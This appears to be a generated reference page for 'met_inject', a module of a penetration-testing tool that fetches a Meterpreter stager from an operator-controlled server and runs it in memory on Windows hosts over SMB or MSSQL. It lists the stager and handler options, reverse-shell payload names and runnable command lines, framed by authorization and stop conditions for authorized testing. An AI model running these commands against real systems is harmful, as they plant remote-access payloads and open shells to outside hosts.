# met_inject

> **Status — Classified compatibility module:** Route: provider-compatible. No independent live result retained.

## Synopsis

Downloads the Meterpreter stager and injects it into memory

## What it does

`met_inject` is an installed NetExec compatibility module described by its official source as: Downloads the Meterpreter stager and injects it into memory. Its declared protocol surface is smb, mssql, and Killshot classifies its implementation route as `provider-compatible`.

## Why and when to use it

Use `met_inject` when that source-defined capability is the authorized objective and a stock module is preferable to recreating its protocol behavior. The `provider-compatible` classification tells the operator whether Killshot can supply the connection objects and hooks the module actually uses.

## Prerequisites and permissions

Supply working smb, mssql authentication, satisfy the product/role/OS conditions stated by the module, and configure its source-declared options (beginning with: SRVHOST     IP hosting of the stager server). The installed metadata reports `requires_admin=not declared`; an undeclared value is not a promise that low privilege is sufficient.

## Successful output and artifacts

Successful `met_inject` output is the module-specific result implied by “Downloads the Meterpreter stager and injects it into memory”, emitted through its declared hooks (`ps_execute`) and native operations (`module-defined`). Killshot does not turn a zero exit code into fabricated evidence; retained output must contain that meaningful result.

## Usage

```text
killshot smb TARGET -u USER [-p '[REDACTED]'|-H NTLM_HASH|-k] -M met_inject [-o NAME=VALUE ...]
```

## Supported Protocols

smb, mssql

## Actions

`execute`

| Property | Value |
|---|---|
| Killshot route | `provider-compatible` |
| Supported protocols from installed source | `smb, mssql` |
| Generic execution hooks | `ps_execute` |
| Native connection operations | `module-defined` |
| Requires admin | `not declared` |
| Upstream opsec-safe declaration | `not declared` |
| Installed source | `/usr/lib/python3/dist-packages/nxc/modules/met_inject.py` |

## Module Options

```text
SRVHOST     IP hosting of the stager server
SRVPORT     Stager port
RAND        Random string given by metasploit (if using web_delivery)
SSL         Stager server use https or http (default: https)

This module is compatable with --obfs, --force-ps32 (PowerShell execution options)

multi/handler method that don't require RAND:
    Set LHOST and LPORT (called SRVHOST and SRVPORT in nxc module options)
    Set payload to one of the following (non-exhaustive list):
        windows/x64/powershell_reverse_tcp
        windows/x64/powershell_reverse_tcp_ssl
Web Delivery Method (exploit/multi/script/web_delivery):
    Set SRVHOST and SRVPORT
    Set target 2 (PSH)
    Set payload to what you want (windows/meterpreter/reverse_https, etc)
        check compatabile payloads with `show payloads`
    Optional: SET URIPATH {custom}
    After running, copy the end of the URL printed (e.g. M5LemwmDHV) and set RAND to that, or whatever you set URIPATH to
```

## Enumerate before running

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-shares execute
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M inventory execute
```

Module check: correlate `met_inject` prerequisites with its documented target, privilege, service, and artifact requirements.

**Positive evidence:** OS/build, current user context, service availability, and an authorized execution route are established. Positive output must identify the intended target and authorized identity, not merely show that port 445 responds.

**Stop conditions:** Do not run `met_inject` when its documented prerequisite evidence is absent. Also do not run when administrative execution is not authorized, service viability is unknown, or the host identity differs from scope.

## Examples

## Runnable compatibility command

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M met_inject -o SRVHOST=audit-srvhost -o SRVPORT=audit-srvport
```

```bash
killshot mssql 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M met_inject -o SRVHOST=audit-srvhost -o SRVPORT=audit-srvport
```

## Evidence

- No module-named retained evidence file was found.

## Routing rule

Native LDAP, SMB, MSSQL, WMI, registry, share, coercion, and connection-object operations remain on the native protocol path. Provider-compatible hooks may use Killshot's execution boundary. A mixed module retains both behaviors.

## Prerequisites and cleanup

Read the module's installed option help before execution. Product-, role-, hardware-, OS-, or vulnerability-specific prerequisites remain mandatory. Mutating modules require a reversible authorized-lab plan; a zero exit code without the module's meaningful result is not a pass.
